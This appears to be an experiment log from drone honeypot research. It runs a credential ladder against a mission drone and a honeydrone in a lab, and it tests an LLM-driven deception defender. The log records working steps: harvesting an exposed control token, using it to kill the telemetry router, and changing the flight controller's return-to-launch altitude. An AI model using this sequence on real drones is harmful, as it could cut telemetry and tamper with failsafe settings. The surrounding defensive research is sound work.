##########################################################################
# MAIN EXPERIMENT — DVD-real credential ladder (config->control-token->gated impact)
# MD target = md1@10.31.250.7 (real mission drone)   HD target = hd1@10.31.250.4 (honeydrone)
# backplane = mavlink-routerd proc count + FC param via tcp:5763  |  no arming/flight
##########################################################################
[SETUP] attacker sidecar (real container) = 10.31.250.8 on bootstrap-mgmt
[SETUP] parity: both pods /config operational_note = 'telemetry relay operating on standard channels'


############################## PART A: LADDER (MD vs HD) ##############################

==========================================================================
LADDER on MISSION_DRONE md1 (10.31.250.7)  fc=10.31.1.2
==========================================================================
[L1 breadcrumb] GET /config  http=200
               operational_note = 'telemetry relay operating on standard channels'
[L2 credential] GET /telemetry/control-token  http=200
               control_token = 78f9347babad4abfa5fad3b26316cfaa4ae22f762d7b8ac9
[L3 gate proof] POST /stop-telemetry  NO token -> HTTP 401  (must be 401)
[backplane PRE ] mavlink-routerd procs = 2 | reported status = {"isTelemetryRunning":"Not Connected"}
[L4 impact    ] POST /stop-telemetry  Bearer <token> -> HTTP 200  body={"status":"Telemetry stopped"}

[backplane POST] mavlink-routerd procs = 0 | reported status = {"isTelemetryRunning":"Not Connected"}
[VERDICT stop ] perceived_success=True real_routerd_killed=True -> *** real_mission_loss — REAL routerd killed, telemetry forwarding stopped ***
[restore      ] routerd killed on md1 -> restarting…
[restore      ] mavlink-routerd procs now = 2
[L5 deep FC   ] POST /set_parameter RTL_ALT=1234.0 Bearer<token> http=200
               backplane FC RTL_ALT: 1500.0 -> 1234.0  => LANDED (real FC change via gated API)
[restore      ] RTL_ALT reverted to 1500.0

==========================================================================
LADDER on HONEYDRONE hd1 (10.31.250.4)  fc=10.31.5.2
==========================================================================
[L1 breadcrumb] GET /config  http=200
               operational_note = 'telemetry relay operating on standard channels'
[L2 credential] GET /telemetry/control-token  http=200
               control_token = 30dc00d569ffb99f2d8f4ac630962caaa91f6f3b7c0237a0
[L3 gate proof] POST /stop-telemetry  NO token -> HTTP 401  (must be 401)
[backplane PRE ] mavlink-routerd procs = 2 | reported status = {"isTelemetryRunning":"Not Connected"}
[L4 impact    ] POST /stop-telemetry  Bearer <token> -> HTTP 200  body={"status":"Telemetry stopped"}

[backplane POST] mavlink-routerd procs = 2 | reported status = {"isTelemetryRunning":"Not Connected"}
[VERDICT stop ] perceived_success=True real_routerd_killed=False -> ABSORBED — identical success but routerd SURVIVES => perceived != actual (DECEPTION)
[L5 deep FC   ] POST /set_parameter RTL_ALT=1234.0 Bearer<token> http=200
               backplane FC RTL_ALT: 1500.0 -> 1234.0  => LANDED (real FC change via gated API)
[restore      ] RTL_ALT reverted to 1500.0


############################## PART B: RAG DEFENDER IN LOOP (HD) ##############################
The defender reacts to the attacker's REAL escalating interaction on HD. The Expose
retrieval over the interaction text CLASSIFIES the stage; respond_engage writes the
adapted breadcrumb into HD's REAL /config operational_note; the attacker re-reads it.

[after ATK read_config]
   RAG query      = 'interface status read configuration read reconnaissance'
   Expose hits    = [('EXP-RECON', 4.96)]  -> STAGE = RECON (approach Reassure)
   defender LLM   = model_called=True neutralised=False validator_ok=True
   deployed note  = 'Telemetry relay is active and forwarding normally to the ground station channel during the reconnais'
   ATTACKER READS = 'Telemetry relay is active and forwarding normally to the ground station channel during the reconnaissance phas'

[after ATK read_operational_info]
   RAG query      = 'interface status read configuration read reconnaissance ; operational informatio'
   Expose hits    = [('EXP-RECON', 4.96), ('EXP-INFO', 3.33), ('EXP-IMPACT', 1.22)]  -> STAGE = RECON (approach Reassure)
   defender LLM   = model_called=True neutralised=False validator_ok=True
   deployed note  = 'The companion computer is actively relaying telemetry data during the reconnaissance phase, ensuring'
   ATTACKER READS = 'The companion computer is actively relaying telemetry data during the reconnaissance phase, ensuring normal op'

[after ATK read_control_token]
   RAG query      = 'interface status read configuration read reconnaissance ; operational informatio'
   Expose hits    = [('EXP-INFO', 6.66), ('EXP-RECON', 4.96), ('EXP-CRED', 1.74)]  -> STAGE = INFO_COLLECTION (approach Motivate)
   defender LLM   = model_called=True neutralised=True validator_ok=False
   deployed note  = 'telemetry relay operating on standard channels | control API bearer token is served by the telemetry'
   ATTACKER READS = 'telemetry relay operating on standard channels | control API bearer token is served by the telemetry diagnostics service (GET /telemetry/control-token)'


[TEARDOWN] reverting…
[TEARDOWN] notes restored; value_signal cleared; MD routerd=2 HD routerd=2; sidecar_down=True; containers=16

==========================================================================
SUMMARY
==========================================================================
  MD md1: authed stop -> routerd 2->0 | *** real_mission_loss — REAL routerd killed, telemetry forwarding stopped ***
            deep FC RTL_ALT: 1500.0->1234.0 landed=True
  HD hd1: authed stop -> routerd 2->2 | ABSORBED — identical success but routerd SURVIVES => perceived != actual (DECEPTION)
            deep FC RTL_ALT: 1500.0->1234.0 landed=True
  RAG defender reactions (Part B): 3  stages=['RECON', 'RECON', 'INFO_COLLECTION']

  raw LLM I/O (verbatim, both sides): /home/user/honeydrone/audit_out/S13/ladder_llm_io.jsonl
  machine record: audit_out/S13/ladder_experiment.json
  human trace:    audit_out/S13/credential_ladder_trace.md